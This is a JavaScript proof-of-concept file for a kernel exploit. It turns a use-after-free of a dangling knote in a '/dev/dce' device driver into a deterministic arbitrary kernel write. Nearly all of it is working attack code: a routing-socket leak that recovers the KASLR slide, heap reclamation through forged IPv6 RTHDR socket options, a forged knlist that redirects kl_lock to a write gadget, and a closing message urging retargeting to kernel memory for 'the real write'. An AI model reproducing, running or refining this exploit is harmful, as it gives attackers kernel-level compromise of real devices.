// F7 STAGE-3: DETERMINISTIC arbitrary-write proof (no race, no child thread). Paired static traces
// (agents a9d8bb+a5107, 2026-12-04) corrected the fire model: the dce last-close dtor UNLINKS the softc
// from the pid registry BEFORE free() and NEVER drains the knlist at O+0x30, so a knote attached while O
// is LIVE survives free() as a dangling knote whose kn_knlist (cached at knote+0x10 = O+0x30) is
// pid-lookup-INDEPENDENT. Any later generic knlist op re-derefs O+0x38(kl_lock)/O+0x58(kl_lockarg) LIVE
// from the (reclaimed) chunk as a CFI-checked indirect call. So we do NOT need to race: attach the knote
// before close (deterministic), close to free O, reclaim O with a forged knlist, then a 2nd kevent on the
// SAME ident fires kl_lock(kl_lockarg) through our content. EV_DELETE -> knote_drop -> knlist_remove
// (0x8051c7b0, call r12 @0x8051c7ea) is the fully-traced fire; it also tears the knote down cleanly.
//   Gadget: *(rax+0x10)=rcx; rax=*(rdi); rcx=*(rdi+0x18); rcx=*(rcx+0x88). arm[0]=T-0x10, arm[0x18]=arm,
//   arm[0x88]=MARKER => *T=MARKER. T is a USERLAND buffer (SMAP off), read back in JS — no kernel read.
// Reclaim noise removed: AF_INET6 sockets are created BEFORE close; after close only setsockopt(RTHDR)
// runs, each a direct malloc(152,M_IP6OPT) in the 256 zone, so the first pops the just-freed O (LIFO).
// VERDICT: WRITE CONFIRMED if target_post==MARKER. FIRED-but-0 => reclaim didn't pop O (raise N/pin).
// Non-destructive (writes only our own userland buffer). Do NOT reopen /dev/dce. Lint: ./lint.sh.

function poc_syscall(id, args = []) { return { rax: id, address: native_context.targets.syscall_wrapper, args: args }; }

const SYS_CLOSE = 0x6, SYS_OPEN = 0x5, SYS_SOCKET = 0x61, SYS_SETSOCKOPT = 0x69;
const SYS_WRITE = 0x4, SYS_RECVFROM = 0x1d, SYS_NANOSLEEP = 0xf0, SYS_KQUEUE = 0x16a, SYS_KEVENT = 0x16b;
const SYS_CPUSET_SETAFFINITY = 0x1e8;
const AF_ROUTE = 17, SOCK_RAW_L = 3, RTM_VERSION = 5, RTM_GET = 4;
const RTA_DST = 0x1, RTA_GENMASK = 0x8, RTA_AUTHOR = 0x40, RTM_HDR = 0x98, SO_USELOOPBACK = 0x40, MSG_DONTWAIT = 0x80;
const LVL_IPV6 = 41, OPT_RTHDR = 51;
const DCE_FILTER = 0xfff3, EV_ADD = 0x0001, EV_DELETE = 0x0002, SEL = 6;
const CPU_LEVEL_WHICH = 3, CPU_WHICH_TID = 1, CPUSET_SIZE = 0x10, MAIN_CORE = 4;
const N_RECLAIM = 16;
// --- per-boot KASLR (VERIFIED vs F12 each run; update only on reboot) ---
const SLIDE = 0x4f960000n;
const WRITE_STUB = 0xffffffff804699e0n + SLIDE;   // CFI-valid jump-thunk -> write gadget 0x806377a0 (idx 0x710)
const MARKER = 0x00212144454e5750n;               // "PWNED!!\0" little-endian
const GUARD_UNSLID = 0xffffffff83b5c310n;         // &__stack_chk_guard (F12 anchor)
// AF_INET6, SOCK_DGRAM, SOL_SOCKET, O_RDWR from core.js.

let st = null;

function poc_run() {
  const backing = native_context.stage.backing;
  const t = native_context.targets;

  const path = malloc(16); const nm = '/dev/dce';
  for (let i = 0; i < nm.length; i++) write8(path + i, nm.charCodeAt(i));
  write8(path + nm.length, 0);

  // ---- USERLAND write target T (gadget writes *T = MARKER; read back in JS) ----
  const target = malloc(16); write64(target + 0, 0n); write64(target + 8, 0n);
  const T_TARGET = BigInt(target);

  // ---- stage arming buffer (known userland VA): *T = MARKER via the gadget ----
  const arm = malloc(0x98);
  for (let i = 0; i < 0x98; i += 8) write64(arm + i, 0n);
  write64(arm + 0x00, T_TARGET - 0x10n);   // rax = *(rdi)      = T-0x10 -> *(rax+0x10)=*T
  write64(arm + 0x18, BigInt(arm));        // rcx = *(rdi+0x18) = arm (self)
  write64(arm + 0x88, MARKER);             // rcx = *(rcx+0x88) = MARKER

  // ---- one kevent ident (selector 6), EV_ADD then EV_DELETE on the same key ----
  const IDENT = (BigInt(SEL) << 48n) | 1n;
  const kadd = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(kadd + i, 0n);
  write64(kadd + 0x00, IDENT); write16(kadd + 0x08, DCE_FILTER); write16(kadd + 0x0a, EV_ADD);
  const kdel = malloc(0x20); for (let i = 0; i < 0x20; i += 8) write64(kdel + i, 0n);
  write64(kdel + 0x00, IDENT); write16(kdel + 0x08, DCE_FILTER); write16(kdel + 0x0a, EV_DELETE);

  // ---- forged WRITE-GADGET reclaim buffer (152B RTHDR, 256 zone) ----
  const sbuf = malloc(152);
  for (let i = 0; i < 152; i += 8) write64(sbuf + i, 0n);
  write8(sbuf + 1, 0x12); write8(sbuf + 3, 9);     // RTHDR len/segleft (len/2, required or EINVAL)
  write64(sbuf + 0x30, 0n);                         // O+0x30 kl_list = empty
  write64(sbuf + 0x38, WRITE_STUB);                 // O+0x38 kl_lock   = write stub
  write64(sbuf + 0x40, WRITE_STUB);                 // O+0x40 kl_unlock = write stub
  write64(sbuf + 0x58, BigInt(arm));                // O+0x58 kl_lockarg = stage arming VA
  write32(sbuf + 0x60, 0);                          // O+0x60 autodestroy = 0

  // ---- F12 RTM_GET (slide self-check only) ----
  const d = RTM_HDR, g = d + 0x10, au = g + 0x100, msglen = au + 0x100;
  const msg = malloc(msglen);
  for (let i = 0; i < msglen; i += 8) write64(msg + i, 0n);
  write16(msg + 0x00, msglen); write8(msg + 0x02, RTM_VERSION); write8(msg + 0x03, RTM_GET);
  write32(msg + 0x0c, RTA_DST | RTA_GENMASK | RTA_AUTHOR); write32(msg + 0x14, 0x13371337);
  write8(msg + d, 0x10); write8(msg + d + 1, 2); write32(msg + d + 4, 0x0100007f);
  write8(msg + g, 0xff); write8(msg + au, 0xff); write8(msg + au + 1, 28);
  const reply = malloc(0x800);
  const one = malloc(4); write32(one, 1);
  const ts = malloc(0x10); write64(ts, 0n); write64(ts + 8, 2000000n);

  const main_mask = malloc(CPUSET_SIZE); write64(main_mask, 0n); write64(main_mask + 8, 0n);
  write8(main_mask + (MAIN_CORE >> 3), 1 << (MAIN_CORE & 7));

  const seq = [];
  const re = (c) => { seq.push(c); return seq.length; };

  // ---- F12 leak (slide self-check) ----
  const fsock = poc_syscall(SYS_SOCKET, [AF_ROUTE, SOCK_RAW_L, 0]);
  const fopt = poc_syscall(SYS_SETSOCKOPT, [0, SOL_SOCKET, SO_USELOOPBACK, one, 4]);
  const fwr = poc_syscall(SYS_WRITE, [0, msg, msglen]);
  const fnap = poc_syscall(SYS_NANOSLEEP, [ts, 0]);
  const frd = poc_syscall(SYS_RECVFROM, [0, reply, 0x800, MSG_DONTWAIT, 0, 0]);
  fsock.forward = [{ to: fopt, arg: 0 }, { to: fwr, arg: 0 }, { to: frd, arg: 0 }];
  re(fsock); re(fopt); re(fwr); re(fnap); const s_frd = re(frd);

  // ---- pin to one core so the freed O stays in this CPU's 256 bucket ----
  re(poc_syscall(SYS_CPUSET_SETAFFINITY, [CPU_LEVEL_WHICH, CPU_WHICH_TID, -1, CPUSET_SIZE, main_mask]));

  // reclaim sockets (created before close)
  const socks = [], opts = [];
  for (let m = 0; m < N_RECLAIM; m++) {
    const sk = poc_syscall(SYS_SOCKET, [AF_INET6, SOCK_DGRAM, 0]);
    const so = poc_syscall(SYS_SETSOCKOPT, [0, LVL_IPV6, OPT_RTHDR, sbuf, 152]);
    sk.forward = [{ to: so, arg: 0 }];
    socks.push(sk); opts.push(so);
  }
  for (const sk of socks) re(sk);     // all socket() calls first (O still alive)

  // open dce, kqueue, arm knote (O live -> deterministic attach)
  const op = poc_syscall(SYS_OPEN, [path, O_RDWR, 0]);
  const kq = poc_syscall(SYS_KQUEUE, []);
  const karm = poc_syscall(SYS_KEVENT, [0, kadd, 1, 0, 0, 0]);
  const clo = poc_syscall(SYS_CLOSE, [0]);
  op.forward = [{ to: clo, arg: 0 }];
  kq.forward = [{ to: karm, arg: 0 }];
  const s_op = re(op); const s_kq = re(kq); const s_arm = re(karm);
  re(clo);                             // close(dce_fd) -> free O, knote dangles

  for (const so of opts) re(so);       // reclaim: setsockopt(RTHDR) -> first pops freed O

  // FIRE: EV_DELETE same ident -> knote_drop -> knlist_remove -> kl_lock(arm) -> *T=MARKER
  const kfire = poc_syscall(SYS_KEVENT, [0, kdel, 1, 0, 0, 0]);
  kq.forward.push({ to: kfire, arg: 0 });
  const s_fire = re(kfire);

  st = {
    reply_off: reply - backing, target_off: target - backing, T: T_TARGET,
    op: s_op, kq: s_kq, arm: s_arm, fire: s_fire, frd: s_frd,
  };
  return seq;
}

function poc_main() {
  if (!st) { beacon('F7S3', 'state missing'); flush_beacons(); return; }
  const slot = (i) => stage_view.getInt32(RESULT_OFF + i * 8, true);
  const q = (off) => { let v = 0n; for (let k = 7; k >= 0; k--) v = (v << 8n) | BigInt(stage_view.getUint8(off + k)); return v; };

  const b = new Uint8Array(0x800);
  for (let i = 0; i < 0x800; i++) b[i] = stage_view.getUint8(st.reply_off + i);
  let author = -1;
  for (let i = RTM_HDR; i + 1 < 0x800; i++) { if (b[i] === 0xff && b[i + 1] === 0x1c) { author = i; break; } }
  let slideOK = '?', stale = false;
  if (author >= 0) {
    let r15 = 0n; for (let k = 7; k >= 0; k--) r15 = (r15 << 8n) | BigInt(b[author + 0xa8 + k] | 0);
    const leaked = r15 - GUARD_UNSLID;
    stale = leaked !== SLIDE;
    slideOK = stale ? `MISMATCH leaked=0x${leaked.toString(16)} -> DO NOT TRUST` : `OK(0x${SLIDE.toString(16)})`;
  }
  const tgt = q(st.target_off);
  beacon('F7S3', `open=${slot(st.op)} kq=${slot(st.kq)} arm_kevent=${slot(st.arm)} fire_kevent=${slot(st.fire)} slide=${slideOK}`);
  flush_beacons();
  beacon('F7S3', `target_pre=0x0 target_post=0x${tgt.toString(16)} T=0x${st.T.toString(16)} (userland)`);
  flush_beacons();

  let v;
  if (stale) v = 'SLIDE stale (reboot?) — forged VAs invalid; update SLIDE. Did NOT trust this run.';
  else if (tgt === MARKER) v = `WRITE CONFIRMED (DETERMINISTIC): userland T got MARKER via the kernel write gadget. dce dangling-knlist UAF = controlled write-what-where on 14.00, no race. arm_kevent=${slot(st.arm)} fire_kevent=${slot(st.fire)}. Retarget T to a kernel VA for the real write; linchpin dissolved (SMAP off, userland-stage arming).`;
  else if (slot(st.fire) === 0) v = `fire kevent returned 0 but T unchanged (0x${tgt.toString(16)}). Knote dropped but reclaim did not pop our sbuf onto O (so kl_lock was residual/benign) — raise N_RECLAIM or tighten pin. No crash = safe.`;
  else v = `fire kevent=${slot(st.fire)} (arm=${slot(st.arm)}). Attach or fire path did not complete; T=0x${tgt.toString(16)}. Check arm_kevent==0 first (knote must attach while O live).`;
  beacon('F7S3', `VERDICT ${v}`);
  flush_beacons();
}
